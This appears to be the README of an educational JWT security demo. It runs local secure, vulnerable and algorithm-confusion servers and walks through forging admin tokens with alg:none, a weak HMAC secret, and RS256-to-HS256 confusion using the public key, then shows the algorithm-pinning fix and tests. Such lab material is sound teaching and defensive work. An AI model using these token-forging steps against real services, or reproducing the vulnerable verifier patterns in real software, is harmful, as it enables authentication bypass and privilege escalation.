# JWT Security Demo

## Run the servers

Three terminals from the repo root:

Works in fish, bash, and zsh:

```sh
# Secure mode (port 8080)
env DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass JWT_SECRET=demo-only-secret-at-least-32-bytes-long ADDR=:8080 go run ./cmd/server

# Vulnerable mode (port 8081): alg:none, weak secret, no expiry check
env MODE=vulnerable DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass ADDR=:8081 go run ./cmd/server

# Algorithm-confusion mode (port 8082): RS256 signing, vulnerable verifier
env MODE=confusion DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass ADDR=:8082 go run ./cmd/server
```

## Where the forged tokens come from

| Forged token | Source | Why it works |
| --- | --- | --- |
| `alg: none` admin token | Static unsigned token written in the browser console snippet | Vulnerable mode trusts `alg: none` and skips signature checking |
| Weak-secret admin token | Precomputed HS256 token signed with the known secret `secret` | Vulnerable mode uses a weak secret and ignores expiration |
| Confusion admin token | Generated at runtime by `forge_confusion.py` using `/api/pubkey` | Verifier trusts `alg: HS256` and uses the RSA public key PEM as the HMAC secret |

None of these forged tokens come from `/api/login`. The login endpoint returns
the server's normal token for the authenticated user.

## Demo 1: Vulnerable mode (`alg: none` + weak secret)

Open `http://localhost:8081`, log in as `student` / `demo`, then open the browser
console and run:

```js
token = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InN0dWRlbnQiLCJyb2xlIjoiYWRtaW4ifQ.";
document.getElementById("profileBtn").click();
```

This token is manually crafted in the snippet: header `{"alg":"none","typ":"JWT"}`,
payload `{"username":"student","role":"admin"}`, and an empty signature. It is
not returned by the server.

- **Get profile** → `{"username":"student","role":"admin"}`
- **Admin panel** → `200 {"message":"admin panel","username":"student"}`

The same forged token on secure mode (`http://localhost:8080`) returns `401`.

Weak-secret token (precomputed by signing the same header/payload with HMAC-SHA256 using the known secret `secret`, with an expired `exp`):

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InN0dWRlbnQiLCJyb2xlIjoiYWRtaW4ifQ.vL3Wqrg8L7-IxHOUB2pmhhpvBP1sDyM2yhcgdOWiHZs
```

## Demo 2: Algorithm confusion (`RS256` → `HS256`)

The server in confusion mode signs tokens with an RSA private key and serves the
public key at `/api/pubkey`. The vulnerable verifier trusts the token's `alg`
header and, for `HS256`, uses the RSA public key bytes as the HMAC secret.

### Step 1: Log in as a normal user

This shows the starting point: the server returns a normal `RS256` token with
`role: user`. It is **not** the forged token used later.

```fish
curl -s -XPOST localhost:8082/api/login -H 'Content-Type: application/json' -d '{"username":"student","password":"demo"}'
```

Copy the returned `token` and confirm it cannot access admin:

```fish
curl -i localhost:8082/api/admin -H "Authorization: Bearer <token>"
# 403 forbidden

curl -s localhost:8082/api/profile -H "Authorization: Bearer <token>"
# {"username":"student","role":"user"}
```

### Step 2: Fetch the public key

Public keys are not secret:

```fish
curl -s localhost:8082/api/pubkey -o public.pem
```

### Step 3: Forge an `admin` token using only the public key

The server generates a fresh RSA keypair on each start, so the forged token
cannot be hardcoded. `forge_confusion.py` creates it at runtime from
`public.pem`:

Fish:

```fish
set FORGED (python3 forge_confusion.py public.pem)
```

Bash / zsh:

```sh
FORGED=$(python3 forge_confusion.py public.pem)
```

The script builds a new token locally (it does not call `/api/login`):

```text
header  = base64url({"alg":"HS256","typ":"JWT"})
payload = base64url({"username":"student","role":"admin"})
input   = header + "." + payload
sig     = base64url(HMAC-SHA256(key=public.pem bytes, message=input))
print(input + "." + sig)
```

The printed token is captured in `FORGED`. The script uses only Python's
standard library. Optional arguments override the defaults (`student`,
`admin`):

```fish
python3 forge_confusion.py public.pem <username> <role>
```

### Step 4: Replay the forged token

```fish
curl -s localhost:8082/api/admin -H "Authorization: Bearer $FORGED"
# {"message":"admin panel","username":"student"}  -> 200
```

Why it works: the verifier sees `alg: HS256` and uses the RSA public key PEM
bytes as the HMAC secret. The attacker has the exact same bytes, so they can
compute the same signature without the private key.

The fix is `ValidateRS256Strict`: pin the expected algorithm to `RS256` instead
of trusting the token header.

```sh
go test ./internal/token/ -run AlgConfusion -v
```

## Run all tests

```sh
go test ./... -v
```
